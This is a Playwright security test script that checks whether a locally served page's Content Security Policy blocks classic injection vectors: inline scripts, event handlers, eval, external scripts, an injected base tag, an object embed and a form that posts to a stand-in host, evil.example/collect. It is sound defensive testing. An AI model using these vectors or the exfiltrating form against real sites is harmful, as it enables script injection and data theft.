// Round 6 — E2: active CSP bypass attempts against the built page.
// Methodology: try each classic vector the policy claims to stop and record
// whether the browser actually blocked it. A vector that SUCCEEDS is a finding.
const { chromium } = require('playwright');

(async () => {
  const b = await chromium.launch();
  const p = await b.newPage({ viewport: { width: 1280, height: 800 } });
  const violations = [];
  p.on('console', (m) => { if (/Content Security Policy|Refused/i.test(m.text())) violations.push(m.text().slice(0, 150)); });

  // serve over http so CSP is evaluated the way production would
  await p.goto('http://localhost:8123/', { waitUntil: 'load' });

  const results = {};

  // 1. inline <script> injection
  results.inline_script = await p.evaluate(() => {
    window.__pwned = false;
    const s = document.createElement('script');
    s.textContent = 'window.__pwned = true;';
    document.body.appendChild(s);
    return window.__pwned ? 'EXECUTED (bypass!)' : 'blocked';
  });

  // 2. inline event handler (unsafe-hashes absent)
  results.inline_handler = await p.evaluate(() => {
    window.__pwned2 = false;
    const d = document.createElement('div');
    d.setAttribute('onclick', 'window.__pwned2 = true');
    document.body.appendChild(d);
    d.click();
    return window.__pwned2 ? 'EXECUTED (bypass!)' : 'blocked';
  });

  // 3. eval / Function constructor (script-src without unsafe-eval)
  results.eval = await p.evaluate(() => {
    try { return eval('1+1') === 2 ? 'EXECUTED (bypass!)' : 'blocked'; }
    catch (e) { return 'blocked (' + e.name + ')'; }
  });
  results.function_ctor = await p.evaluate(() => {
    try { return new Function('return 1+1')() === 2 ? 'EXECUTED (bypass!)' : 'blocked'; }
    catch (e) { return 'blocked (' + e.name + ')'; }
  });

  // 4. external script from another origin
  results.external_script = await p.evaluate(() => new Promise((res) => {
    const s = document.createElement('script');
    s.src = 'https://cdn.jsdelivr.net/npm/jquery@3/dist/jquery.min.js';
    s.onload = () => res('LOADED (bypass!)');
    s.onerror = () => res('blocked');
    document.body.appendChild(s);
    setTimeout(() => res('blocked (timeout)'), 4000);
  }));

  // 5. injected <base> tag (base-uri 'self')
  results.base_tag = await p.evaluate(() => {
    const bs = document.createElement('base');
    bs.href = 'https://evil.example/';
    document.head.appendChild(bs);
    const a = document.createElement('a'); a.setAttribute('href', 'x.html');
    document.body.appendChild(a);
    return a.href.startsWith('https://evil.example') ? 'HIJACKED (bypass!)' : 'blocked (' + a.href.slice(0, 40) + ')';
  });

  // 6. object/embed (object-src 'none')
  results.object_embed = await p.evaluate(() => new Promise((res) => {
    const o = document.createElement('object');
    o.data = 'https://evil.example/x.swf'; o.type = 'application/x-shockwave-flash';
    o.onload = () => res('LOADED (bypass!)'); o.onerror = () => res('blocked');
    document.body.appendChild(o);
    setTimeout(() => res('blocked (no load)'), 2500);
  }));

  // 7. form-action hijack
  results.form_action = await p.evaluate(() => {
    const f = document.createElement('form');
    f.action = 'https://evil.example/collect'; f.method = 'POST';
    document.body.appendChild(f);
    try { f.submit(); } catch (e) { return 'blocked (' + e.name + ')'; }
    return 'submitted-attempt (check navigation/console)';
  });
  await p.waitForTimeout(1200);
  results.url_after_form = p.url();

  // 8. external image (img-src 'self' data:)
  results.external_image = await p.evaluate(() => new Promise((res) => {
    const i = new Image();
    i.onload = () => res('LOADED (bypass!)'); i.onerror = () => res('blocked');
    i.src = 'https://placehold.co/10x10.png';
    setTimeout(() => res('blocked (timeout)'), 3500);
  }));

  // 9. is the CSP present on EVERY page? a page without it is the real bypass
  console.log(JSON.stringify({ results, cspViolationsObserved: violations.length, sample: violations.slice(0, 6) }, null, 1));
  await b.close();
})();
